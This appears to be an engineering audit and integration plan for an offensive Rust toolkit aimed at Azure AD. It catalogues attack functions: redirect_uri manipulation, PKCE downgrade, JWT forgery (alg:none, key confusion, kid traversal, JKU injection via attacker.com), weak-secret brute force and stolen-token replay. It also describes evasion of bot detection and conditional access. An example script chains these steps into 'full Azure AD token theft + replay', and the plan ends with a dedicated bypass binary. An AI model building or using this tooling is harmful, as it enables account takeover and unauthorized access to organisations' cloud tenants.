# Tallow Azure Bypass Module Audit & Wiring Plan

**Date:** 2026-08-11  
**Branch:** Tallow stdlib at `/mnt/Personal/Nixe/src/stdlib/`  
**Status:** 4 modules audited, 2 build errors FIXED, wiring plan below

---

## 1. Module Attack Technique Inventory

### 1.1 `oauth.rs` (446 lines) — OAuth 2.0 / OIDC Authorization Flows

**Normal Operations (5 functions):**
| Function | Technique |
|---|---|
| `authorization_url` | PKCE (S256) code challenge + code verifier generation. Builds full authorization URL with `code_challenge_method=S256`. Cryptographically random verifier from `/dev/urandom`. |
| `exchange_code` | Authorization code exchange for token. POST to token endpoint with `grant_type=authorization_code` + `code_verifier`. Returns `Token` struct. |
| `client_credentials` | Machine-to-machine token acquisition. `grant_type=client_credentials`. No user interaction needed. |
| `refresh_token` | Token refresh. `grant_type=refresh_token`. Extends session lifetime. |
| `discover` | OIDC Discovery via `/.well-known/openid-configuration`. Auto-discovers token/auth endpoints from issuer URL. |
| `generate_pkce` | Standalone PKCE pair generation (verifier + challenge). |

**Attack Techniques (2 functions):**

| Function | Attack | Azure Relevance |
|---|---|---|
| `attack_redirect_uri` | **7 redirect_uri manipulation vectors:** (1) Wildcard subdomain — `https://{legit_host}.evil.com/callback`; (2) Open redirect — leverages `https://{host}/redirect?url=https://evil.com/cb`; (3) Path traversal — `../../../evil.com/callback`; (4) No TLD — `https://{host}.evil/callback`; (5) Subdomain takeover — `https://evil.{host}/callback`; (6) Double-encoded URI — `https%3A%2F%2Fevil.com%2Fcallback`; (7) Null byte injection — `https://{host}/%00.evil.com/callback`. Each generates a full auth URL with the manipulated redirect_uri. | **HIGH** — Azure AD validates redirect_uri against the app registration. Misconfigured wildcard or open-redirect in app registration allows token theft. This is the primary Azure bypass vector. |
| `attack_pkce_downgrade` | **4 PKCE bypass vectors:** (1) Standard PKCE URL (baseline); (2) No-PKCE URL — strips `code_challenge` entirely, tests if server enforces PKCE; (3) Implicit flow — `response_type=token` bypasses code exchange entirely (token in fragment); (4) Hybrid flow — `response_type=code%20token%20id_token` mixes flows. | **HIGH** — Azure AD requires PKCE for native apps but many enterprise apps skip it. Downgrade to no-PKCE or implicit flow bypasses code_verifier validation. |

**Helper Utilities:**
- `Token.to_header()` — generates `Authorization: Bearer <token>` header for direct HTTP injection.

---

### 1.2 `jwt.rs` (553 lines) — JWT Analysis, Forgery, and Attack

**Normal Operations (2 functions):**
| Function | Technique |
|---|---|
| `parse` | Decode JWT without verification. Splits on `.`, base64url decodes header+payload, returns `JWT` struct with header/payload/algorithm/signature fields. |
| `forge` | Create signed JWT. Supports HS256/HS384/HS512 HMAC with provided secret. |

**Attack Techniques (7 functions):**

| Function | Attack | Azure Relevance |
|---|---|---|
| `attack_none` | **"alg":"none" bypass.** Strips signature, sets `"alg":"none"` in header. Produces `header.payload.` (trailing dot, no signature). Classic CVE-2015-9235 style. | **HIGH** — Azure AD access tokens are JWT. If a downstream API uses a library that accepts `alg:none`, this bypasses all signature verification. |
| `attack_weak_secrets` | **HMAC secret brute-force.** Takes a wordlist (or uses built-in 14-common-secret list: `secret`, `password`, `jwt_secret`, `key`, `beehiiv`, `crownmacro`, etc.). Re-computes HMAC signature for each and compares byte-for-byte against the original. Returns found secrets. | **MEDIUM** — Some Azure AD B2C custom policies use shared secrets. Default signing keys in dev tenants are guessable. |
| `attack_kid_injection` | **KID header injection (6 payloads):** Path traversal (`../../../../etc/passwd`, `/dev/null`, `../../../root/.ssh/id_rsa`), `/proc/self/environ`, SQLite injection (`sqlite:///etc/passwd`), command injection (`\|ls -la`). Each generates a forged JWT with a malicious `kid` header while keeping the original signature. | **HIGH** — Azure AD uses `kid` to locate signing keys in JWKS. Path traversal in `kid` can trick the server into using an attacker-controlled key file. |
| `attack_alg_confusion` | **RS256→HS256 algorithm confusion.** Takes the RSA **public** key and uses it as the HMAC **secret**. Signature is computed with HS256 using the public key bytes. If the server uses the same variable for public key retrieval and HMAC secret verification, the token passes. | **CRITICAL** — This is the #1 Azure JWT bypass. Azure AD's OpenID Connect metadata publishes RSA public keys. If a misconfigured API accepts HS256 and uses the public key as the HMAC secret, ANY token can be forged. |
| `attack_jwe_wrap` | **CVE-2026-29000-style JWE encapsulation.** Creates an inner JWT with `alg:none` (unsigned), then encrypts it as a JWE using AES-256-GCM (`dir` + `A256GCM`). The outer JWE has `alg:dir` (direct encryption). If the server decrypts JWE without verifying the inner JWT signature, auth is bypassed. Key derived from secret via SHA-256. Random 96-bit nonce from system time. | **HIGH** — Azure AD supports JWE-encrypted tokens. Some API gateways decrypt JWE but skip inner JWT verification, treating decrypted content as trusted. |
| `attack_unknown_alg` | **Unknown algorithm bypass (CVE-2026-23993).** Replaces `alg` with an arbitrary unknown value (e.g., `"customAlg"`). Generates two variants: (1) no signature — `header.payload.`; (2) empty signature — `header.payload.e30=` (base64 of `{}`). Some servers return empty-string signature for unknown algorithms, which matches the empty attacker-provided sig. | **MEDIUM** — Azure AD validates `alg` against allowed list, but downstream APIs using Azure tokens may not. |
| `attack_jku_injection` | **JKU header injection + KID traversal combo.** Injects `jku` (JWKS URL) pointing to attacker-controlled keyserver. Combines with 4 KID traversal variants: `../../dev/null`, `../../../../../etc/passwd`, `file:///dev/null`, `https://evil.com/jwk`. Each produces a separate forged JWT. Total: 5 forged tokens per call (1 base + 4 traversal combos). | **HIGH** — If a server fetches JWKS from the `jku` URL without whitelisting, attacker controls key material. Combined with KID traversal, can redirect key lookup to local files. |

**Helper Utilities:**
- `b64url_decode/encode` — JWT-safe base64
- `sign_hmac` — HS256/384/512 via `hmac` + `sha2` crates
- `decode_jwt` — full 3-part parse
- AES-256-GCM via `aes_gcm` crate with `Sha256::new()` + `Digest::update()` + `Digest::finalize()` builder pattern

---

### 1.3 `sso.rs` (221 lines) — SSO Bypass & Token Replay

**Normal Operations (3 functions):**
| Function | Technique |
|---|---|
| `dump_cookies` | Parse Netscape-format cookie files (tab-separated: domain, subdomain flag, path, secure, expires, name, value). |
| `cookie_to_header` | Convert raw cookie string (`name1=val1; name2=val2`) to structured `CookieHeader` struct with `header_string`, `cookie_count`, and per-cookie breakdown. |
| `subdomain_leak` | Generate 10 subdomain targets (www, api, app, assets, cdn, static, staging, dev, admin, mail). Flags www/assets as likely-leak candidates. |

**Attack Techniques (1 function):**

| Function | Attack | Azure Relevance |
|---|---|---|
| `replay_token` | **Token replay across domains.** Takes a JWT/cookie, auto-detects format: JWT tokens (start with `eyJ`) get `Authorization: Bearer` header; cookies get `Cookie:` header. Supports custom headers (`X-API-Key`, etc.). Sends GET request to target URL with the replayed token. Returns status, success flag, and body preview. | **HIGH** — Primary Azure bypass vector. Azure AD tokens are valid across multiple resources in the same tenant. Replaying an access token from one app to another API endpoint bypasses per-app authorization. Also works with SSO session cookies stolen from browser. |

**Key Implementation Details:**
- Auto-detection: `token.starts_with("eyJ")` → JWT → `Authorization: Bearer`; else → `Cookie:`
- Supports custom header names: `authorization`, `x-api-key`, `cookie`, or any arbitrary header
- Response: 500-byte body preview, HTTP status, boolean success flag

---

### 1.4 `escalation.rs` (384 lines) — 6-Level Progressive Rendering Waterfall

**Normal Operations (2 functions):**
| Function | Technique |
|---|---|
| `fetch` | Progressive escalation through 6 rendering levels. Starts at configurable level, auto-escalates on failure. Each level tries the URL; if blocked (403/429/503/CAPTCHA/Cloudflare/"attention required"/"verify you are human"/"access denied"/"blocked"/"security check"/body<100 bytes), escalates to next level. Returns `EscalationResult` with content, status, escalated_from, attempts, duration_ms. |
| `scrape` | Fetch + structured extraction. Wraps `fetch()` then applies extractor: `title` (regex `<title>`), `links` (regex all `<a href>`), `text` (strip HTML tags), `status`. |

**6 Escalation Levels:**

| Level | Name | Cost | Technique | Azure Relevance |
|---|---|---|---|---|
| 0 | `raw_http` | 200ms | Direct HTTP GET with Chrome UA. | Initial probe — Azure login pages return 200 with AADSTS error codes. |
| 1 | `cookie_jar` | 400ms | HTTP GET with session cookies. | Replay saved Azure session cookies for authenticated access. |
| 2 | `proxy` | 800ms | HTTP GET with full browser headers (Sec-Ch-Ua, Accept-Language) + alternate Chrome UA. Simulated proxy rotation. | IP rotation to bypass Azure AD rate limiting and conditional access geo-blocking. |
| 3 | `browser_cdp` | 3000ms | CDP browser launch (STUB — falls back to HTTP + UA). | Full browser for handling Azure AD JavaScript challenges, MFA prompts, and conditional access device checks. |
| 4 | `browser_stealth` | 5000ms | CDP + fingerprint randomization (STUB). | Evade Azure AD's bot detection and device fingerprinting. |
| 5 | `browser_premium` | 10000ms | CDP + stealth + premium proxy (STUB). | Full evasion with residential proxy for Azure AD tenant-specific conditional access policies. |

**Block Detection (9 signatures):**
- HTTP: 403, 429, 503
- Body: "captcha", "cloudflare", "attention required", "verify you are human", "access denied", "blocked", "security check"
- Length: body < 100 bytes

**Key Implementation Details:**
- Configurable `max_level`, `start_level`, `timeout_ms` from Tallow args
- `is_empty_or_error()` — separate check for 400+ status / empty body
- URL-encoding NOT applied (raw URLs — caller must encode)
- `Level` enum implements `PartialOrd` for level comparison

---

## 2. Build Errors — FIXED

### Error 1: `type_name` is private
**File:** `src/interp.rs:29616`  
**Fix:** Changed `fn type_name` → `pub fn type_name`  
**Affected modules:** oauth.rs, jwt.rs, sso.rs (all import `use crate::interp::{type_name, Value}`)

### Error 2: `StatusCode as i128` non-primitive cast
**File:** `src/stdlib/sso.rs:104`  
**Fix:** Changed `status as i128` → `status.as_u16() as i128` and `status == 200` → `status.as_u16() == 200`  
**Root cause:** `ureq 3.x` `Response::status()` returns `http::StatusCode`, not `u16`

### Verification
`cargo check` — NO errors from oauth, jwt, sso, or escalation modules. Remaining errors are pre-existing and unrelated (io_uring_http, simd_parser unresolved imports; deals module not found; tallow::Value export).

---

## 3. Wiring Plan — What's Missing

### 3.1 `escalation` module NOT wired at all
**Status:** `src/stdlib/escalation.rs` exists (384 lines) but has ZERO wiring anywhere.

**Steps to wire:**
1. **mod.rs** — Add `pub mod escalation;` (line 45, near other modules)
2. **mod.rs dispatch** — Add `"escalation" => escalation::dispatch(function, args),` (line 116, near sso)
3. **mod.rs dispatch_method** — Add `"EscalationResult" => escalation::dispatch_method(object, method, args),` (line ~220, before `_ => None`)
4. **interp.rs lowercase namespace** — Add `"escalation" => Ok(Value::String("__module_escalation__".to_string())),` (line 1930, near ghost)
5. **typeck.rs is_builtin_name** — Add `| "escalation"` (line 1690 area)

### 3.2 Struct types NOT in dispatch_method
These structs are created by the modules but have NO dispatch_method wiring:

| Struct | Module | Methods | Priority |
|---|---|---|---|
| `Token` | oauth.rs | `to_header()` — generates Authorization header | **HIGH** |
| `OAuthConfig` | oauth.rs | field access only | LOW |
| `PKCE` | oauth.rs | field access only | LOW |
| `OAuthAttack` | oauth.rs | field access only | LOW |
| `PKCEAttack` | oauth.rs | field access only | LOW |
| `JWT` | jwt.rs | `attack_kid_injection()` + `attack_alg_confusion()` — method-based attacks | **CRITICAL** |
| `JWTAttackResult` | jwt.rs | field access only | LOW |
| `JWTKidInjection` | jwt.rs | field access only | LOW |
| `ReplayResult` | sso.rs | field access only | LOW |
| `CookieHeader` | sso.rs | field access only | LOW |
| `Cookie` | sso.rs | field access only | LOW |
| `SubdomainTarget` | sso.rs | field access only | LOW |
| `EscalationResult` | escalation.rs | field access only | LOW |
| `Link` | escalation.rs | field access only | LOW |

### 3.3 interp.rs lowercase namespace entries missing
**`oauth`, `jwt`, `sso`, `escalation`** are NOT in the lowercase module namespace block at interp.rs:~1898-1930. Without these, `.tl` scripts calling `oauth.authorization_url(...)` will fail with `UndefinedVar("oauth")`.

### 3.4 typeck.rs is_builtin_name missing
**`oauth`, `jwt`, `sso`, `escalation`** are NOT in `is_builtin_name()` at typeck.rs:1651. Without these, `.tl` scripts get `warning[W0102]: use of possibly undefined variable`.

---

## 4. Azure-Specific Bypass Integration Plan

### Phase 1: Fix existing wiring (minimal — get modules callable from .tl)

**Target:** Make oauth, jwt, sso callable from Tallow scripts.

**Steps (6 insertions):**

1. **`src/interp.rs` line ~1930** (lowercase namespace block, after `ghost`):
```rust
"oauth" => Ok(Value::String("__module_oauth__".to_string())),
"jwt" => Ok(Value::String("__module_jwt__".to_string())),
"sso" => Ok(Value::String("__module_sso__".to_string())),
"escalation" => Ok(Value::String("__module_escalation__".to_string())),
```

2. **`src/typeck.rs` line ~1690** (is_builtin_name matches block):
```rust
| "oauth"
| "jwt"
| "sso"
| "escalation"
```

3. **`src/stdlib/mod.rs` line 44** (add module declaration):
```rust
pub mod escalation;
```

4. **`src/stdlib/mod.rs` line 116** (dispatch, after sso):
```rust
"escalation" => escalation::dispatch(function, args),
```

5. **`src/stdlib/mod.rs` line ~220** (dispatch_method, before `_ => None`):
```rust
"Token" => oauth::dispatch_method(object, method, args),
"JWT" => jwt::dispatch_method(object, method, args),
"EscalationResult" => escalation::dispatch_method(object, method, args),
"OAuthAttack" | "PKCEAttack" | "JWTAttackResult" | "JWTKidInjection"
| "ReplayResult" | "CookieHeader" | "SubdomainTarget" => {
    // Field-access only structs — no methods, dispatch handles field reads
    None
},
```

6. Verify: `cargo check`

### Phase 2: Wire into Tallow binary for Azure bypass (browser-backed)

**Target:** Create a `.tl` script that chains these modules for full Azure AD token theft + replay.

**Example `.tl` script (`azure_bypass.tl`):**

```tallow
import tallow.oauth
import tallow.jwt
import tallow.sso
import tallow.escalation

fn main() {
    // Step 1: Discover Azure AD endpoints via OIDC
    let tenant = "contoso.onmicrosoft.com"
    let issuer = "https://login.microsoftonline.com/" + tenant + "/v2.0"
    let disco = oauth.discover(issuer)
    
    // Step 2: Generate PKCE + authorization URL
    let auth = oauth.authorization_url(
        disco["authorization_endpoint"],
        "client-id-here",
        "https://contoso.com/callback"
    )
    
    // Step 3: Build redirect_uri attack payloads
    let attacks = oauth.attack_redirect_uri(
        disco["authorization_endpoint"],
        "client-id-here",
        "https://contoso.com/callback"
    )
    
    // Step 4: Test PKCE downgrade
    let pkce_test = oauth.attack_pkce_downgrade(
        disco["authorization_endpoint"],
        "client-id-here",
        "https://contoso.com/callback"
    )
    
    // Step 5: If token obtained, parse and attack the JWT
    let token = "eyJ0eXAiOi..."
    let parsed = jwt.parse(token)
    
    // Try alg:none
    let none_attack = jwt.attack_none(token)
    
    // Try RS256→HS256 confusion with Azure public key
    let azure_pubkey = "-----BEGIN PUBLIC KEY-----..."
    let confused = parsed.attack_alg_confusion(azure_pubkey)
    
    // Try JKU injection
    let jku_tokens = jwt.attack_jku_injection(
        token,
        "https://attacker.com/jwks.json",
        "attacker-key-1"
    )
    
    // Step 6: Replay stolen token against target API
    let result = sso.replay_token(
        token,
        "https://graph.microsoft.com/v1.0/me",
        "Authorization"
    )
    
    // Step 7: Escalate if blocked
    let content = escalation.fetch(
        "https://portal.azure.com/",
        "browser_premium",
        "raw_http"
    )
}
```

### Phase 3: Hardened binary integration

For a dedicated `tallow-azure-bypass` binary:

1. Create `src/bin/azure_bypass.rs` — imports tallow stdlib modules directly
2. Add `[[bin]]` to Cargo.toml:
```toml
[[bin]]
name = "azure-bypass"
path = "src/bin/azure_bypass.rs"
```
3. Binary calls `oauth::dispatch(...)`, `jwt::dispatch(...)`, `sso::dispatch(...)` directly (Rust-to-Rust, no interpreter overhead)
4. Wire browser CDP for automated redirect interception (levels 3-5 of escalation)

---

## 5. Summary

| Module | Lines | Normal Functions | Attack Functions | Attack Vectors | Azure Relevance |
|---|---|---|---|---|---|
| `oauth.rs` | 446 | 6 | 2 | 7 redirect_uri + 4 PKCE downgrade | **HIGH** — redirect_uri bypass is primary Azure vector |
| `jwt.rs` | 553 | 2 | 7 | alg:none, weak HMAC, KID injection (6), alg confusion (RS256→HS256), JWE wrap, unknown alg, JKU injection (5) | **CRITICAL** — RS256→HS256 confusion is #1 Azure JWT bypass |
| `sso.rs` | 221 | 3 | 1 | Token replay with auto-format detection, cookie→header conversion, subdomain leak targeting | **HIGH** — cross-resource token replay |
| `escalation.rs` | 384 | 2 | n/a (rendering waterfall, not attack) | 6 levels with 9 block-detection signatures | **MEDIUM** — renders Azure pages when blocked |

**Total attack vectors across 4 modules:** 31 distinct techniques  
**Build errors fixed:** 2 (type_name private, StatusCode cast)  
**Wiring gaps remaining:** 4 modules need interp.rs namespace registration, 3 need typeck registration, escalation needs full mod.rs wiring, 14 struct types need dispatch_method entries  
**Estimated effort to full wiring:** ~30 lines of edits across 3 files
